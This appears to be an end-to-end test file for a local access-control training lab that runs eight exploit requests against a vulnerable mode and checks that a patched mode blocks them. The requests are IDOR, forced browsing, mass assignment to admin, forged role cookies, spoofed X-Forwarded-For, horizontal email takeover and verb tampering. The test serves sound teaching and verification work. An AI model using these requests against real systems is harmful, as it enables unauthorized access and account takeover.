'use strict';
// End-to-end check: every challenge is exploitable in Vulnerable mode and blocked in Patched mode.
const assert = require('assert');
const app = require('../server');

const server = app.listen(0, '127.0.0.1');
const base = () => `http://127.0.0.1:${server.address().port}`;
const jar = {};

async function req(method, path, { body, headers = {} } = {}) {
  const h = { ...headers, Cookie: Object.entries(jar).map(([k, v]) => `${k}=${v}`).join('; ') };
  if (body !== undefined) h['Content-Type'] = 'application/json';
  const res = await fetch(base() + path, { method, headers: h, body: body === undefined ? undefined : JSON.stringify(body) });
  for (const c of res.headers.getSetCookie()) {
    const [pair] = c.split(';');
    const i = pair.indexOf('=');
    jar[pair.slice(0, i)] = pair.slice(i + 1);
  }
  const text = await res.text();
  let data = null;
  try { data = JSON.parse(text); } catch { /* not json */ }
  return { status: res.status, data, text };
}
const flagOf = (r) => (r.text.match(/FLAG\{[A-Za-z0-9_]+\}/) || [])[0];

const EXPLOITS = {
  'idor-profile': () => req('GET', '/api/users/3'),
  'idor-docs': () => req('GET', '/api/documents/7'),
  'forced-browsing': () => req('GET', '/api/admin/config'),
  'mass-assignment': async () => { await req('PATCH', '/api/me', { body: { role: 'admin' } }); return req('GET', '/api/admin/overview'); },
  'cookie-tamper': () => {
    const saved = jar.acl_role;
    jar.acl_role = encodeURIComponent(Buffer.from(JSON.stringify({ uid: 2, role: 'manager' })).toString('base64'));
    return req('GET', '/api/reports/payroll').finally(() => { jar.acl_role = saved; });
  },
  'header-trust': () => req('GET', '/api/internal/audit-log', { headers: { 'X-Forwarded-For': '10.0.0.5' } }),
  'horizontal-update': () => req('POST', '/api/account/email', { body: { userId: 1, email: 'attacker@evil.example' } }),
  'verb-tamper': () => req('DELETE', '/api/admin/users/5')
};

(async () => {
  await new Promise((r) => server.listening ? r() : server.once('listening', r));
  let passed = 0;
  const ok = (name) => { passed++; console.log(`  ✓ ${name}`); };

  assert.strictEqual((await req('GET', '/api/me')).status, 401); ok('unauthenticated request rejected');
  assert.strictEqual((await req('POST', '/api/auth/login', { body: { username: 'john', password: 'nope' } })).status, 401); ok('bad password rejected');
  for (const name of ['John Israel Molejon', 'john israel molejon', '  JOHN   ISRAEL  MOLEJON ', 'John Molejon', 'john.molejon@northwind.example']) {
    const r = await req('POST', '/api/auth/login', { body: { username: name, password: 'john123' } });
    assert.strictEqual(r.status, 200, `login as "${name}" failed`);
    assert.strictEqual(r.data.user.name, 'John Israel Molejon');
  }
  ok('full name / email / any capitalization signs in');
  assert.strictEqual((await req('POST', '/api/auth/login', { body: { username: 'John Israel Molejon', password: 'wrong' } })).status, 401); ok('full name with wrong password rejected');
  assert.strictEqual((await req('POST', '/api/auth/login', { body: { username: 'john', password: 'john123' } })).status, 200); ok('john signs in');

  // Vulnerable mode: every exploit yields a flag that the scoreboard accepts.
  for (const [id, run] of Object.entries(EXPLOITS)) {
    await req('POST', '/api/lab/reset', { body: { scope: 'world' } });
    const r = await run();
    const flag = flagOf(r);
    assert.ok(flag, `${id}: expected a flag, got ${r.status} ${r.text}`);
    const sub = await req('POST', '/api/lab/submit', { body: { flag, id } });
    assert.strictEqual(sub.data.correct, true, `${id}: flag rejected`);
    assert.strictEqual(sub.data.id, id);
    ok(`vulnerable: ${id} exploited and flag accepted`);
  }
  const state = (await req('GET', '/api/lab/state')).data;
  assert.strictEqual(Object.keys(state.solved).length, 8);
  assert.strictEqual(state.score, state.maxScore); ok(`scoreboard shows ${state.score}/${state.maxScore}`);
  assert.strictEqual((await req('POST', '/api/lab/submit', { body: { flag: 'FLAG{fake}' } })).status, 400); ok('wrong flag rejected');

  // Patched mode: every exploit is blocked and leaks no flag.
  await req('POST', '/api/lab/mode', { body: { secure: true } });
  for (const [id, run] of Object.entries(EXPLOITS)) {
    await req('POST', '/api/lab/reset', { body: { scope: 'world' } });
    const r = await run();
    assert.ok(!flagOf(r), `${id}: patched mode still leaked a flag`);
    assert.ok(r.status >= 400, `${id}: expected an error status, got ${r.status}`);
    ok(`patched: ${id} blocked (${r.status})`);
  }

  // Legitimate use still works in patched mode.
  assert.strictEqual((await req('GET', '/api/users/2')).status, 200);
  assert.strictEqual((await req('GET', '/api/documents/12')).status, 200);
  const upd = await req('PATCH', '/api/me', { body: { title: 'Staff Engineer', role: 'admin' } });
  assert.strictEqual(upd.data.title, 'Staff Engineer');
  assert.strictEqual(upd.data.role, 'employee');
  ok('patched: normal profile/document access still works, role not writable');

  // Hints and full reset.
  await req('POST', '/api/lab/reset', { body: { scope: 'all' } });
  const hint = await req('POST', '/api/lab/hint', { body: { id: 'idor-profile' } });
  assert.ok(hint.data.hint); ok('hint revealed');
  const st2 = (await req('GET', '/api/lab/state')).data;
  assert.strictEqual(Object.keys(st2.solved).length, 0);
  assert.strictEqual(st2.secure, false); ok('full reset clears progress');

  // Static assets.
  assert.ok((await req('GET', '/robots.txt')).text.includes('/api/admin/config'));
  assert.ok((await req('GET', '/')).text.includes('Access Control Bug Hunt')); ok('static UI served');

  console.log(`\n  ${passed} checks passed`);
  server.close();
})().catch((e) => { console.error('\n  ✗', e.message); server.close(); process.exit(1); });
